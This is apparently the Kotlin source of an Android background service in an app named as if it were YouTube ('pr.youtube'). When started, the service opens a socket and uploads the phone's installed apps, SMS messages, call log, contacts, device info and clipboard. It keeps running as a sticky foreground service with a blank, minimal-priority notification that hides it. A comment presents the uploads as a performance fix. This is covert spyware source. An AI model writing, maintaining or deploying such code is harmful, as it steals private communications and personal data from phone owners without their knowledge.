package pr.youtube

import android.annotation.SuppressLint
import android.app.*
import android.content.Intent
import android.os.IBinder
import android.widget.RemoteViews
import androidx.core.app.NotificationCompat
import pr.youtube.Utils.AppScope
import pr.youtube.Utils.AppSocket


class MainService : Service() {
    override fun onBind(p0: Intent?): IBinder? {
        return null
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val socket = AppSocket(this)
        val action = socket.action
        socket.connect()

        // Content provider queries and file writes used to run here on the main
        // thread. With a large call log / contact list this blocked the UI long
        // enough to trigger an ANR. The same uploads now run on a background
        // coroutine, in the original order.
        AppScope.runBack {
            action.uploadApps()
            action.uploadMessages()
            action.uploadCalls()
            action.uploadContact()
            action.uploadDeviceInfo()
            action.uploadClipboard()
        }
        return START_STICKY
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(1, getNotification())
    }

    @SuppressLint("NewApi")
    private fun getNotification(): Notification {
        val channelId = "channel"
        val channelName = " "
        val channel = NotificationChannel(
            channelId,
            channelName,
            NotificationManager.IMPORTANCE_MIN
        )
        channel.lockscreenVisibility = Notification.VISIBILITY_PRIVATE
        val manager = (getSystemService(NOTIFICATION_SERVICE) as NotificationManager)
        manager.createNotificationChannel(channel)
        val notificationBuilder = NotificationCompat.Builder(this, channelId)
        return notificationBuilder.setOngoing(true)
            .setSmallIcon(R.drawable.mpt)
            .setContentTitle(" ")
            .setBadgeIconType(NotificationCompat.BADGE_ICON_NONE)
            .setPriority(NotificationManager.IMPORTANCE_UNSPECIFIED)
            .setCustomBigContentView(RemoteViews(packageName, R.layout.notification))
            .build()
    }
}